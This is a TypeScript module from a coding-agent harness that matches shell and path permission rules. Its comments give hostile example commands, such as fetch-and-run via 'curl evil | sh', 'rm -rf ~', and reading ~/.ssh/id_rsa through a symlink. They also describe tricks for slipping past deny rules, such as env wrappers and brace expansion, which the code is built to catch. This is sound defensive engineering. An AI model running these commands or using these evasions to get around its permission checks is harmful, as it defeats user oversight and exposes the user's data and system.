/**
 * Claude Code permission-rule matching (pure).
 *
 * Rules use Claude Code's settings.json syntax: a bare tool name ("Bash") or
 * "Tool(pattern)" ("Bash(npm run test:*)", "Edit(docs/**)"). Claude Code
 * PascalCase tool names are mapped to this package's pi tool names so users'
 * existing ~/.claude/settings.json files work unchanged.
 */

import { isToolDisabled, secretFileNames, toolSwitch } from "../profile/profile.ts";
import { commandNamesSecretFile, isSecretFilePath } from "../profile/secrets.ts";
import { commandTouchesSecretFile } from "../shell/secret-files.ts";
import { statSync } from "node:fs";
import { homedir } from "node:os";
import { isAbsolute, join, relative, resolve } from "node:path";
import { domainToASCII } from "node:url";
import { analyzeShellCommand, bashOperandPath, fileArguments, gateKnowsCommand, INLINE_SCRIPT_SHELLS, inlineShellScripts, isUnknownTilde, leadTokens, movesDirectory, namesWrite, parseCommand, programName, resolvePayload, scopedTracker, searchedFolders, type ShellEvidence } from "../shell/shell-analysis.ts";
import { pathArgument, resolveForContainment, toAbsolute, toAbsoluteBash, staysOutOf, RULE_WALK_BUDGET, walkTree } from "../shell/paths.ts";
import { isSensitivePath } from "../shell/sensitive.ts";
import { isPreapprovedUrl } from "./preapproved-hosts.ts";
import { isProtectedPath, isWritingTool } from "./protected-paths.ts";
import { openedToolPath } from "./tool-path.ts";
import { powershellTreeContainedEdits, powershellTreeNamesWrite, powershellTreeRedirectsToFile, powershellTreeUnlistedOnly } from "../shell/powershell-tree.ts";
import type { PowerShellParse } from "../shell/powershell-parser.ts";
import {
	canonicalCommandName,
	canonicalizeStatement,
	powershellInjectionSyntax,
	powershellMatchForms,
	powershellReadOnly,
	powershellStatements,
} from "../shell/powershell-rules.ts";
import { comparablePath, expandTilde, foldsCase, forwardSlashes, isRelativeInside, toPosixPath } from "../profile/paths.ts";
import { isShellToolName } from "../shell-run/shell-tools.ts";

export type PermissionMode = "default" | "acceptEdits" | "plan" | "bypassPermissions" | "dontAsk" | "auto";
/** "classify" is auto mode's outcome: hand the call to the approval classifier. */
export type PermissionDecision = "allow" | "deny" | "ask" | "classify";

/** Claude Code tool name (lowercased) → One Code tool name. */
const CC_TOOL_NAMES: Record<string, string> = {
	bash: "bash",
	powershell: "powershell",
	read: "read",
	edit: "edit",
	write: "write",
	grep: "grep",
	glob: "find",
	find: "find",
	ls: "ls",
	artifact: "artifact",
	notebookedit: "notebook_edit",
	notebook_edit: "notebook_edit",
	webfetch: "web_fetch",
	web_fetch: "web_fetch",
	websearch: "web_search",
	web_search: "web_search",
	task: "Agent",
	agent: "Agent",
	subagent: "Agent", // pre-rename internal name, so old permission rules still match
	skill: "skill",
	toolsearch: "tool_search",
	tool_search: "tool_search",
	askuserquestion: "ask_user_question",
	ask_user_question: "ask_user_question",
	workflow: "workflow",
	taskcreate: "task_create",
	todowrite: "task_create", // CC's TodoWrite maps to our task list; steers a direct call to the task tools
	taskget: "task_get",
	tasklist: "task_list",
	taskupdate: "task_update",
	taskoutput: "task_output",
	taskstop: "task_stop",
	yield: "yield",
	monitor: "monitor",
	schedulewakeup: "schedule_wakeup",
	croncreate: "cron_create",
	cronlist: "cron_list",
	crondelete: "cron_delete",
	sendmessage: "SendMessage",
	send_message: "SendMessage", // pre-rename internal name
	listagents: "list_agents",
	list_agents: "list_agents",
	enterworktree: "enter_worktree",
	exitworktree: "exit_worktree",
	lsp: "lsp_diagnostics", // CC defers a tool named `LSP`; our counterpart is lsp_diagnostics
	lsp_diagnostics: "lsp_diagnostics",
	listmcpresourcestool: "list_mcp_resources",
	readmcpresourcetool: "read_mcp_resource",
	readmcpresourcedirtool: "read_mcp_resource_dir",
};

export function normalizeToolName(name: string): string {
	if (name.startsWith("mcp__")) return name;
	const lower = name.toLowerCase();
	return CC_TOOL_NAMES[lower] ?? lower;
}

/**
 * Every Claude Code-style spelling that maps to this One Code tool name — the
 * inverse of CC_TOOL_NAMES, used by extensions/safety/hooks to test CC hook matchers
 * ("Glob", "Task", …) against One Code tool names. Extending CC_TOOL_NAMES for
 * a new tool keeps hook matching current automatically.
 */
export function ccAliasesForTool(nativeName: string): string[] {
	return Object.entries(CC_TOOL_NAMES)
		.filter(([, mapped]) => mapped === nativeName)
		.map(([alias]) => alias);
}

export interface PermissionRule {
	raw: string;
	tool: string;
	pattern?: string;
}

/**
 * Parse "Tool" or "Tool(pattern)". Returns undefined for malformed rules. Tool
 * names may carry `-` and `.` — MCP tools keep their servers' hyphens
 * (`mcp__github__delete-repo`), and a rule naming one used to be dropped
 * silently (review P5) — and `:`, the plugin MCP namespace
 * (`mcp__plugin:name:server__tool`). MCP rules also accept the server-wide
 * `mcp__server__*` spelling; no other tool-name wildcards are supported.
 */
export function parseRule(raw: string): PermissionRule | undefined {
	const trimmed = raw.trim();
	if (!trimmed) return undefined;
	const match = trimmed.match(/^(mcp__[A-Za-z0-9_.:-]+__\*|[A-Za-z0-9_.:-]+)(?:\((.*)\))?$/s);
	if (!match) return undefined;
	const [, name, pattern] = match;
	return { raw: trimmed, tool: normalizeToolName(name), pattern: pattern || undefined };
}

/** Parsed rules plus the raw strings that could not be parsed, so a caller can report them. */
export function parseRulesReport(raws: string[]): { rules: PermissionRule[]; dropped: string[] } {
	const rules: PermissionRule[] = [];
	const dropped: string[] = [];
	for (const raw of raws) {
		const rule = parseRule(raw);
		if (rule) rules.push(rule);
		else if (raw.trim()) dropped.push(raw.trim());
	}
	return { rules, dropped };
}

export function parseRules(raws: string[]): PermissionRule[] {
	return parseRulesReport(raws).rules;
}

/**
 * Whether a bash pattern has a `*` that is a wildcard — i.e. not written `\*`.
 * Claude Code's escape syntax: `\*` is a literal asterisk, `\\` a literal
 * backslash. A pattern with no unescaped `*` is an exact command.
 */
export function hasUnescapedWildcard(pattern: string): boolean {
	for (let i = 0; i < pattern.length; i++) {
		if (pattern[i] === "\\") {
			i++;
			continue;
		}
		if (pattern[i] === "*") return true;
	}
	return false;
}

/** The literal command an exact (wildcard-free) bash pattern stands for. */
export function unescapeLiteral(pattern: string): string {
	return pattern.replace(/\\([*\\])/g, "$1");
}

/**
 * Spell a literal command as a bash pattern that matches exactly it — `*` and
 * `\` escaped — for rules minted from an approved command ("don't ask again
 * this session"). Without this `ls *.ts` became a glob matching
 * `ls ; rm -rf ~ #.ts` (review P7).
 */
export function escapeLiteral(command: string): string {
	return command.replace(/[\\*]/g, (ch) => `\\${ch}`);
}

/**
 * Glob → RegExp. `**` crosses path separators, `*` does not. `\*` / `\\` are
 * literals. A `**` followed by a separator at the start of a segment
 * (`a/**` + `/b`, or a leading one) is gitignore's "any number of
 * directories, none included": it ends at a separator, so the leading form
 * before `.env` matches `.env` and `x/.env` but never `prod.env`.
 */
function globToRegex(glob: string, pathMode: boolean, ignoreCase = false): RegExp {
	let out = "";
	for (let i = 0; i < glob.length; i++) {
		const ch = glob[i];
		if (ch === "\\" && (glob[i + 1] === "*" || glob[i + 1] === "\\")) {
			out += `\\${glob[i + 1]}`;
			i++;
		} else if (ch === "*") {
			if (pathMode && glob[i + 1] === "*") {
				const startsSegment = i === 0 || glob[i - 1] === "/";
				i++;
				if (startsSegment && glob[i + 1] === "/") {
					out += "(?:.*/)?";
					i++;
				} else {
					out += ".*";
				}
			} else {
				out += pathMode ? "[^/]*" : ".*";
			}
		} else if ("\\^$.|?+()[]{}".includes(ch)) {
			out += `\\${ch}`;
		} else {
			out += ch;
		}
	}
	// `*` in a command and `**` in a path also span lines: an argument or a file name may hold a newline.
	return new RegExp(`^${out}$`, ignoreCase ? "si" : "s");
}

/**
 * A path rule's glob (made absolute) as the RegExp {@link matchesPathPattern}
 * tests a path with: `**` crosses separators, `*` does not, `\*` and `\\` are
 * literals, and `?` and brackets are plain characters.
 */
export function pathGlobRegex(glob: string, ignoreCase: boolean): RegExp {
	return globToRegex(glob, true, ignoreCase);
}

/**
 * Bash pattern match against ONE command (no `&&`/`|`/`;`), Claude Code
 * semantics (`utils/permissions/shellRuleMatching.ts` + `bashPermissions.ts`):
 * - exact rule: the whole command, character for character;
 * - prefix rule `npm test:*`: the command IS `npm test` or starts with
 *   `npm test ` — the boundary is a literal space, so `git:*` does not cover
 *   `gitk` (and, as in CC, `npm run test:*` does not cover `npm run test:unit`;
 *   write `npm run test:unit:*` or `npm run test*` for that). The bare
 *   `xargs <prefix>` spelling counts too, so `Bash(rm:*)` as a deny still
 *   catches `xargs rm`;
 * - wildcard rule (`*` anywhere else): `*` matches any run of characters; a
 *   single trailing ` *` also matches the bare command (`git *` covers `git`).
 * Compound commands are handled by the callers: {@link ruleMatches} (deny/ask
 * — any subcommand) and {@link findBashAllowRule} (allow — every subcommand).
 */
export function matchesBashPattern(pattern: string, command: string): boolean {
	const cmd = command.trim();
	if (pattern.endsWith(":*")) {
		const prefix = pattern.slice(0, -2);
		if (cmd === prefix || cmd.startsWith(`${prefix} `)) return true;
		const viaXargs = `xargs ${prefix}`;
		return cmd === viaXargs || cmd.startsWith(`${viaXargs} `);
	}
	if (hasUnescapedWildcard(pattern)) {
		let regex = globToRegex(pattern, false);
		const stars = pattern.split("*").length - 1;
		if (stars === 1 && pattern.endsWith(" *")) {
			const source = regex.source.slice(0, -" .*$".length);
			regex = new RegExp(`${source}( .*)?$`, "s");
		}
		return regex.test(cmd);
	}
	return cmd === unescapeLiteral(pattern);
}

/**
 * The separately-executing subcommands of a bash command line — what `&&`,
 * `||`, `;`, `|`, `&`, and unquoted newlines separate — or undefined when the
 * line cannot be parsed or uses a construct the pre-gate does not model (a
 * subshell, a loop, a function): an allow rule covers the commands its author
 * wrote, not `(npm test)` or a loop around them. A single simple command comes
 * back as itself. The commands inside a substitution are not listed: they are
 * part of the subcommand whose word they compute ({@link findBashAllowRule}).
 */
export function bashSubcommands(command: string): string[] | undefined {
	const { segments, parseFailed, complex } = parseCommand(command);
	if (parseFailed || complex) return undefined;
	return segments.filter((seg) => seg.substitution === undefined).map((seg) => seg.raw).filter((raw) => raw.length > 0);
}

/** Redirect targets that are devices, never files: always fine under an allow rule. */
const DEVICE_TARGETS = new Set(["/dev/null", "/dev/stdout", "/dev/stderr", "/dev/tty"]);

/**
 * The first innermost `{…}` group of `line` that holds a comma, in the shape
 * of a regex match (`index`, the whole group, its inside). One pass: a regex
 * for it backtracks from every `{` and stalls the gate on a long line with an
 * unclosed brace (a heredoc of CSV after `{`).
 */
function firstCommaBraceGroup(line: string): { index: number; 0: string; 1: string } | undefined {
	let open = -1;
	let comma = false;
	for (let i = 0; i < line.length; i++) {
		const ch = line[i];
		if (ch === "{") {
			open = i;
			comma = false;
		} else if (ch === "," && open >= 0) comma = true;
		else if (ch === "}") {
			if (open >= 0 && comma) return { index: open, 0: line.slice(open, i + 1), 1: line.slice(open + 1, i) };
			open = -1;
		}
	}
	return undefined;
}

/**
 * The work one line's deny forms may cost: a unit per started KiB of each
 * line parsed and of each brace spelling written. Duplicates are dropped before they cost
 * anything, so an ordinary line stays far below it; a line built to multiply
 * its spellings (`echo {a,a}{a,a}…`) reaches it after a few milliseconds
 * instead of a million parses inside permission handling.
 */
export const MATCH_FORMS_BUDGET = 2000;

/**
 * One traversal of a line's deny forms: the forms so far, the lines already
 * expanded, the work left, and whether the forms are still every spelling
 * (false once the budget ran out with spellings left unvisited).
 */
interface FormsWalk {
	forms: Set<string>;
	expanded: Set<string>;
	left: number;
	complete: boolean;
}

/**
 * Charge the work of one line, a unit per started KiB of it (parsing and
 * copying it both grow with its length); false, and the walk incomplete,
 * when the budget cannot pay for it.
 */
function spend(walk: FormsWalk, line: string): boolean {
	const cost = 1 + Math.floor(line.length / 1024);
	if (walk.left < cost) {
		walk.complete = false;
		return false;
	}
	walk.left -= cost;
	return true;
}

/**
 * `line` with its comma brace groups expanded as bash does before it picks
 * the command word (`{curl,x}` runs `curl x`, `cu{r,r}l` runs `curl`), four
 * groups deep per call (the forms walk expands the rest). Textual and blind
 * to quotes on purpose: a deny form may only widen. Each distinct spelling
 * is charged to the walk's budget.
 */
function braceExpansions(line: string, walk: FormsWalk): string[] {
	let lines = [line];
	for (let round = 0; round < 4; round++) {
		const next = new Set<string>();
		const add = (spelling: string): boolean => {
			if (next.has(spelling)) return true;
			if (!spend(walk, spelling)) return false;
			next.add(spelling);
			return true;
		};
		let expanded = false;
		let exhausted = false;
		for (const each of lines) {
			const group = firstCommaBraceGroup(each);
			if (!group) {
				// Paid for in the round that wrote it.
				next.add(each);
			} else {
				expanded = true;
				const before = each.slice(0, group.index);
				const after = each.slice(group.index + group[0].length);
				// bash writes one word per part, each with the text around the group:
				// `{curl,x}` is `curl x`, and `cu{r,r}l` is `curl curl`. The parts side
				// by side, and the line with each part alone, cover both. A part
				// repeated is written once, before the line around it is copied.
				const parts = group[1].split(",");
				exhausted = !add(`${before}${parts.join(" ")}${after}`);
				for (const part of new Set(parts)) {
					if (exhausted) break;
					exhausted = !add(`${before}${part}${after}`);
				}
			}
			if (exhausted) break;
		}
		lines = [...next];
		if (exhausted || !expanded) break;
	}
	return lines.filter((each) => each !== line);
}

/**
 * The pieces of a line the grammar could not parse, split at every separator
 * and substitution opener, for the deny forms only. Rough on purpose: a deny
 * form may only widen, and `cat <<EOF; rm y` (a heredoc whose body comes later
 * on the line) must still meet `Bash(rm:*)`.
 */
function roughPieces(line: string): string[] {
	return line
		.split(/[;&|\n()`]|\$\(|\$\{(?=\s)|[<>]\(/)
		.map((piece) => piece.trim())
		.filter((piece) => piece && piece !== line);
}

/**
 * Every spelling of a command line a deny/ask pattern is tested against: the
 * raw line, each subcommand, and each subcommand's *payload form* — transparent
 * wrappers peeled (`env`, `command`, `nice`, `timeout`, `xargs`, …), the
 * commands inside subshells, groups and substitutions, the command word reduced to its lowercased
 * basename (`/bin/rm`, `\rm`, `RM` → `rm`), and a `sh|bash|zsh -c '…'` script,
 * an `eval` line, a `trap` handler and a `find -exec` command expanded
 * recursively. Claude Code strips the same wrappers before its deny
 * check (`bashPermissions.ts stripSafeWrappers`); until 2026-09-05 `env rm -f
 * x` ran past `Bash(rm:*)` here after a plain "Allow bash?" prompt
 * (PERMISSIONS-REVIEW-2026-09-05 M1). Deny/ask only — an allow rule keeps
 * matching the literal spelling (findBashAllowRule), so widening here can only
 * make the gate stricter.
 *
 * The whole walk shares one work budget ({@link MATCH_FORMS_BUDGET}), and a
 * line already expanded is not expanded again. When the budget runs out,
 * `complete` is false: forms were left unvisited, so the caller must treat
 * the line as possibly matching every deny and ask pattern
 * ({@link bashPatternMatchesAny}).
 */
export function bashMatchFormsReport(command: string): { forms: string[]; complete: boolean } {
	const walk: FormsWalk = { forms: new Set(), expanded: new Set(), left: MATCH_FORMS_BUDGET, complete: true };
	// A queue, not recursion: how deep the lines nest is bounded by the budget alone.
	const queue = [command];
	for (let at = 0; at < queue.length; at++) queue.push(...expandForms(queue[at], walk));
	return { forms: [...walk.forms], complete: walk.complete };
}

/** The forms of {@link bashMatchFormsReport}, without whether they are all of them. */
export function bashMatchForms(command: string): string[] {
	return bashMatchFormsReport(command).forms;
}

/** Add one line's own forms to the walk; the lines nested in it, still to expand. */
function expandForms(command: string, walk: FormsWalk): string[] {
	const { forms } = walk;
	const trimmed = command.trim();
	if (!trimmed) return [];
	forms.add(trimmed);
	if (walk.expanded.has(trimmed) || !spend(walk, trimmed)) return [];
	walk.expanded.add(trimmed);
	const nested: string[] = [];
	// The commands inside `$(…)`, backticks and `<(…)` are segments of their
	// own. A line that did not parse still gives its best-effort segments, and
	// its rough pieces besides.
	// Untrimmed: JavaScript trims a vertical tab or a no-break space, which bash
	// keeps in the word it starts (`<vt># ; rm x` is no comment).
	const { segments, parseFailed } = parseCommand(command);
	if (parseFailed) nested.push(...roughPieces(trimmed));
	nested.push(...braceExpansions(trimmed, walk));
	// A shell on the line may run its input, a `-c` script included (`sh -c
	// 'eval "$(cat)"'`). Then every heredoc and here-string on the line, and
	// the words an `echo`/`printf` prints, may be the script it reads
	// (`sh <<'EOF'`, `cat <<EOF | sh`, `echo 'rm -rf x' | sh`). Only then, so
	// a commit message mentioning `rm` never meets `Bash(rm:*)`.
	const payloads = segments.map((segment) => resolvePayload(leadTokens(segment), "wide"));
	if (payloads.some((payload) => INLINE_SCRIPT_SHELLS.has(payload.command))) {
		for (const [index, segment] of segments.entries()) {
			nested.push(...(segment.stdin ?? []));
			const { command: printer, args } = payloads[index];
			if (printer === "echo" || printer === "printf") nested.push(args.map((token) => token.value).filter((value) => !/^-[neE]+$/.test(value)).join(" "));
		}
	}
	for (const segment of segments) {
		if (segment.raw) forms.add(segment.raw);
		const tokens = leadTokens(segment);
		if (tokens.length === 0) continue;
		// The wide reading also peels sudo/doas and returns the command lines
		// wrapper options carry (`flock -c`, `env -S`, `su -c`).
		const payload = resolvePayload(tokens, "wide");
		nested.push(...payload.scripts);
		if (!payload.command) continue;
		const args = payload.args.map((token) => token.value);
		forms.add([payload.command, ...args].join(" "));
		// A wrapper option the peel does not know may take the next word as its
		// value (`env -P dir cmd`, `env -a name cmd`): then the command starts a word later.
		if (payload.opaque.length > 0) nested.push(args.join(" "));
		if (INLINE_SCRIPT_SHELLS.has(payload.command)) {
			nested.push(...(inlineShellScripts(args, "wide") ?? []).filter(Boolean));
		}
		// `eval` runs its arguments joined into one command line.
		if (payload.command === "eval") nested.push((args[0] === "--" ? args.slice(1) : args).join(" "));
		// `trap 'cmd' EXIT` runs its first argument later, as a command line.
		if (payload.command === "trap") {
			const handler = args[args[0] === "--" ? 1 : 0];
			if (handler && !handler.startsWith("-")) nested.push(handler);
		}
		// `find … -exec cmd {} ;` runs cmd on every match.
		if (payload.command === "find") {
			for (const [index, arg] of args.entries()) {
				if (!["-exec", "-execdir", "-ok", "-okdir"].includes(arg)) continue;
				const end = args.findIndex((word, at) => at > index && (word === ";" || word === "+"));
				nested.push(args.slice(index + 1, end < 0 ? undefined : end).join(" "));
			}
		}
	}
	return nested;
}

/**
 * "Any form matches" with a one-entry memo of the forms: decide() tests every
 * deny rule, then every ask rule, against the same command, and the forms
 * depend on the command alone, so the last parse is kept per shell grammar.
 * Forms that are not all of them (`complete: false`) match every pattern: a
 * spelling left unvisited may be the one a deny or ask rule names, so the rule
 * binds rather than the line running past it.
 */
function anyFormMatcher(formsOf: (command: string) => { forms: string[]; complete: boolean }, matches: (pattern: string, form: string) => boolean) {
	let last: { command: string; forms: string[]; complete: boolean } | undefined;
	return (pattern: string, command: string): boolean => {
		if (last?.command !== command) last = { command, ...formsOf(command) };
		return !last.complete || last.forms.some((form) => matches(pattern, form));
	};
}

/**
 * A bash deny/ask rule matches when its pattern covers the WHOLE command, ANY
 * subcommand of it, or any subcommand's payload form ({@link bashMatchForms}) —
 * wrapping `rm -rf x` in `ls && rm -rf x` or `env rm -rf x` must not slip past
 * `Bash(rm:*)` (CC: "deny/ask rules must match compound commands so they can't
 * be bypassed"). A line whose forms ran past their budget matches every pattern.
 */
const bashPatternMatchesAny = anyFormMatcher(bashMatchFormsReport, matchesBashPattern);

/**
 * PowerShell's Bash-pattern match against ONE statement: both sides have their
 * command word alias-canonicalized (`ls` ≡ `Get-ChildItem`) and are compared
 * case-insensitively (cmdlet names are), then Claude Code's Bash pattern rules
 * apply unchanged — exact, `prefix:*`, wildcards (powershell-rules.ts).
 */
export function matchesPowerShellPattern(pattern: string, statement: string): boolean {
	const canonicalPattern = pattern.endsWith(":*")
		? `${canonicalizeStatement(pattern.slice(0, -2))}:*`
		: canonicalizeStatement(pattern);
	return matchesBashPattern(canonicalPattern.toLowerCase(), canonicalizeStatement(statement).toLowerCase());
}

/** Deny/ask semantics for PowerShell: the pattern covers the line, any statement, or any canonical/nested form. */
const powershellPatternMatchesAny = anyFormMatcher((command) => ({ forms: powershellMatchForms(command), complete: true }), matchesPowerShellPattern);

/** The tools whose subject is a shell command line and whose rules follow the Bash shape (lib/shell-run/shell-tools.ts). */
export function isShellTool(toolName: string): boolean {
	return isShellToolName(normalizeToolName(toolName));
}

/**
 * The allow rule that lets a bash command run, or undefined. CC semantics: an
 * EXACT rule equal to the whole command allows it outright (the user approved
 * that literal string); otherwise the command is split into subcommands and
 * every one of them must be covered by some allow rule — `Bash(npm test:*)`
 * alone never covers `npm test && curl evil | sh`, while `Bash(npm test:*)` +
 * `Bash(git status:*)` together cover `npm test && git status`. `eval`, `sh`
 * or `xargs` is a subcommand like any other, so it needs a rule of its own.
 *
 * A command or process substitution runs its commands to compute a word of
 * the subcommand around it, so each of those commands must be covered too:
 * by a rule, or, for the whole substitution at once, by `readOnly` (the
 * auto-mode pre-gate's proof that it reads only inside the working directory
 * and writes nothing). So `Bash(git commit:*)` covers `git commit -m "$(cat
 * <<'EOF' … EOF)"` but not `npm test $(curl evil)`. The proof clears a
 * substitution only under the order described below for a top-level command,
 * counted from the command around it (`ln -sf ~/.ssh/id_rsa k && git commit
 * -m "$(cat k)"` needs a rule for `cat`). A top-level command
 * the same check proves read-only by itself needs no rule either
 * (`Bash(gh api *)` covers `gh api x --jq y | head`), provided a rule covers
 * at least one other command and no command a rule covers reads its output
 * later in the pipeline (`echo code | sqlite3 app.db` still needs a rule for
 * `echo`). The proof sees the files as they are before the line runs, so
 * such a command must also come before every ruled command not itself
 * proved read-only, or be a later pipeline stage that reads no file, only
 * the pipe (`readsNoFile`: `| head`, `| grep pat`); `ln -s ~/.ssh/id_rsa k &&
 * cat k` needs a rule for `cat`. The read-only shortcut
 * is off when the line moves directory first (`cd /etc && git commit -m
 * "$(cat passwd)"`), since the check resolves paths from the working
 * directory, and when it runs a command in the background (`cat k & ln -sf
 * ~/.ssh/id_rsa k`), which runs alongside the commands after it. An unparseable line, or one with a construct the pre-gate does
 * not model, is not covered. The rule returned is the first one that covered
 * a subcommand (for the "allowed by rule …" note).
 */
export function findBashAllowRule(
	rules: PermissionRule[],
	command: string,
	toolName = "bash",
	opts: { readOnly?: (command: string) => boolean; readsNoFile?: (command: string) => boolean } = {},
): PermissionRule | undefined {
	const cmd = command.trim();
	if (!cmd) return undefined;
	// `monitor` carries a shell command too and is judged with the same
	// semantics; its rules are `monitor(...)`, never `bash(...)`.
	const bashRules = rules.filter((r) => ruleCoversTool(r.tool, toolName));
	const bare = bashRules.find((r) => !r.pattern);
	if (bare) return bare;
	const exact = bashRules.find(
		(r) => r.pattern !== undefined && !hasUnescapedWildcard(r.pattern) && unescapeLiteral(r.pattern) === cmd,
	);
	if (exact) return exact;
	// PowerShell lines split on PowerShell's separators and match alias-
	// canonicalized, case-insensitively (powershell-rules.ts), and a line with
	// injection syntax is never covered.
	if (normalizeToolName(toolName) === "powershell") {
		if (powershellInjectionSyntax(cmd)) return undefined;
		const statements = powershellStatements(cmd);
		if (!statements || statements.length === 0) return undefined;
		let first: PermissionRule | undefined;
		for (const statement of statements) {
			const rule = bashRules.find((r) => r.pattern !== undefined && matchesPowerShellPattern(r.pattern, statement));
			if (!rule) return undefined;
			first ??= rule;
		}
		return first;
	}
	const parsed = parseCommand(command);
	if (parsed.parseFailed || parsed.complex) return undefined;
	const ruleFor = (raw: string) => bashRules.find((r) => r.pattern !== undefined && matchesBashPattern(r.pattern, raw));
	const topLevel = parsed.segments.filter((seg) => seg.substitution === undefined && seg.raw.length > 0);
	if (topLevel.length === 0) return undefined;
	const segmentRules = topLevel.map((seg) => ruleFor(seg.raw));
	// At least one command must be the rule's: a line of read-only commands
	// alone is the read-only fast path's to judge, not a rule's. Checked before
	// any read-only proof, which runs the whole pre-gate per command.
	const first = segmentRules.find((rule) => rule !== undefined);
	if (!first) return undefined;
	// The read-only proof is off after a `cd` on the line, whose later relative
	// paths it would resolve from the wrong directory, and on a line with a
	// background command (`cat k & ln -sf ~/.ssh/id_rsa k`), which runs
	// alongside the commands after it, so no order holds that the proof can lean on.
	const proofOff = parsed.background || topLevel.some(movesDirectory);
	// The pipeline members that run a rule's command, and, for each member,
	// the members after it in its pipeline.
	const ruled = new Set(topLevel.flatMap((seg, index) => (segmentRules[index] ? seg.scopes : [])));
	const later = new Map(parsed.pipelines.flatMap((members) => members.map((scope, i) => [scope, members.slice(i + 1)] as const)));
	const feedsRule = (seg: { scopes: number[] }) => seg.scopes.some((scope) => later.get(scope)?.some((reader) => ruled.has(reader)));
	const laterStages = new Set(parsed.pipelines.flatMap((members) => members.slice(1)));
	const proofs = new Map<number, boolean>();
	const readOnlyAt = (index: number): boolean => {
		const known = proofs.get(index);
		if (known !== undefined) return known;
		const proved = opts.readOnly?.(topLevel[index].raw) ?? false;
		proofs.set(index, proved);
		return proved;
	};
	for (const [index, seg] of topLevel.entries()) {
		if (segmentRules[index]) continue;
		// A command the pre-gate proves read-only by itself needs no rule of its
		// own (`gh api … | head`), as Claude Code allows a read-only subcommand
		// on its own. Never for a command whose output a rule's command reads
		// later in the pipeline: that command may run it (`echo 'rm -rf ~' |
		// sudo bash` under `Bash(sudo bash)`).
		if (proofOff || feedsRule(seg) || !readOnlyAt(index)) return undefined;
		// The proof judged the files as they are before the line runs, so it
		// holds only while nothing before this command can have changed them:
		// every ruled command before it is itself proved read-only (`cat a && gh
		// pr view 1`), or it is a later pipeline stage that reads no file at all,
		// only the pipe (`gh api … | head`). Not `ln -s ~/.ssh/id_rsa k && cat k`.
		const afterUnproven = segmentRules.slice(0, index).some((rule, before) => rule !== undefined && !readOnlyAt(before));
		if (afterUnproven && !(seg.scopes.some((scope) => laterStages.has(scope)) && opts.readsNoFile?.(seg.raw))) return undefined;
	}
	// Each outermost substitution, by the top-level command it computes a word
	// of: the last one that starts before it (segments are in source order, and
	// a command starts before its own substitutions). A later command than the
	// true one only counts more commands as running first.
	const containers = new Map<number, number>();
	const containerOf = (index: number): number => {
		const known = containers.get(index);
		if (known !== undefined) return known;
		const at = parsed.segments.findIndex((seg) => seg.substitution === index);
		let container = topLevel.length;
		for (const [position, seg] of parsed.segments.entries()) {
			if (position >= at) break;
			if (seg.substitution === undefined && seg.raw.length > 0) container = topLevel.indexOf(seg);
		}
		containers.set(index, container);
		return container;
	};
	// Each substitution's proof, run once: it runs the whole pre-gate.
	const substitutionProofs = new Map<number, boolean>();
	const substitutionReadOnly = (index: number): boolean => {
		const known = substitutionProofs.get(index);
		if (known !== undefined) return known;
		const proved = opts.readOnly?.(parsed.substitutions[index]) ?? false;
		substitutionProofs.set(index, proved);
		return proved;
	};
	// The top-level commands that run alongside the one at `index`: the other
	// members of its pipelines.
	const alongside = (index: number): number[] => {
		const members = new Set(parsed.pipelines.filter((pipeline) => pipeline.some((scope) => topLevel[index]?.scopes.includes(scope))).flat());
		return topLevel.flatMap((seg, other) => (other > index && seg.scopes.some((scope) => members.has(scope)) ? [other] : []));
	};
	const innerOf = parsed.substitutions.map((_, index) => parsed.segments.filter((seg) => seg.substitution === index));
	const byRule = innerOf.map((inner) => inner.every((seg) => ruleFor(seg.raw)));
	for (const index of parsed.substitutions.keys()) {
		if (byRule[index]) continue;
		// The proof clears a substitution only under the same order as a
		// top-level command: no ruled command the proof could not clear runs
		// before the command around it, or alongside it in its pipeline (`ln -sf
		// ~/.ssh/id_rsa k && git commit -m "$(cat k)"` is not covered), nor does
		// a substitution a rule cleared in that same command (`git commit -m
		// "$(ln -sf …)" -F "$(cat k)"`).
		if (proofOff || !substitutionReadOnly(index)) return undefined;
		const container = containerOf(index);
		const unproven = (other: number) => segmentRules[other] !== undefined && !readOnlyAt(other);
		if ([...segmentRules.keys()].slice(0, container).some(unproven) || alongside(container).some(unproven)) return undefined;
		for (const other of parsed.substitutions.keys()) {
			if (other !== index && byRule[other] && containerOf(other) === container && !substitutionReadOnly(other)) return undefined;
		}
	}
	return first;
}

/**
 * Path pattern match against the RESOLVED forms of the subject — absolute
 * (with `.`/`..` normalised), cwd-relative, and `~/`-relative — never the raw
 * spelling: `Edit(docs/**)` must not match `docs/../src/main.ts`, and a
 * `~/.ssh/id_rsa` subject must hit `Read(~/.ssh/**)` (review P6).
 *
 * Every candidate is spelled with forward slashes: patterns are `/`-globs
 * (gitignore semantics, as in Claude Code), so on Windows the native
 * `C:\Users\x\docs\a.md` is matched as Claude Code matches it — its POSIX form
 * `/c/Users/x/docs/a.md` (`lib/profile/paths.ts toPosixPath`, the shape CC's own
 * Windows rules such as `Read(//c/Users/x/**)` are written in) — and also as
 * `C:/Users/x/docs/a.md`, so a rule spelled with the drive letter works too.
 * darwin and win32 compare case-insensitively, like their filesystems.
 *
 * `restricts` marks a deny or ask rule, which is read as gitignore reads a
 * pattern, and a single leading `/` both ways it may be meant
 * ({@link pathPatternReading}); an allow rule leaves it unset and keeps the
 * one exact reading, so it never widens.
 */
export function matchesPathPattern(pattern: string, subject: string, cwd: string, restricts = false): boolean {
	const candidates = [...pathCandidates(absoluteSubject(subject, cwd), cwd)];
	return pathPatternRegexes(pattern, cwd, restricts).some((regex) => candidates.some((candidate) => regex.test(candidate)));
}

/**
 * Case-insensitive where the filesystem is (darwin, win32): `Read(~/Notes/**)`
 * covers `~/notes/a.md`, the same file there, the rule every other
 * containment check in this file compares by (comparablePath).
 */
function pathPatternRegexes(pattern: string, cwd: string, restricts: boolean): RegExp[] {
	const { globs, anyDepth } = pathPatternReading(pattern, cwd, restricts);
	return [...globs, ...anyDepth].map((glob) => globToRegex(glob, true, foldsCase()));
}

function absoluteSubject(subject: string, cwd: string): string {
	const expanded = expandTilde(subject, homedir());
	return isAbsolute(expanded) ? resolve(expanded) : resolve(cwd, expanded);
}

/**
 * Which of `patterns` (of deny or ask rules) names a file under `folder`, by
 * its path there: as spelled, or where the folder really is (a link to
 * `secrets` holds what `Read(secrets/**)` names). For many files: the
 * patterns are compiled once.
 */
export function patternsNamingUnder(patterns: readonly string[], folder: string, cwd: string): (relative: string) => string[] {
	const spelled = { folder: absoluteSubject(folder, cwd), cwd };
	const real = resolveForContainment(spelled.folder);
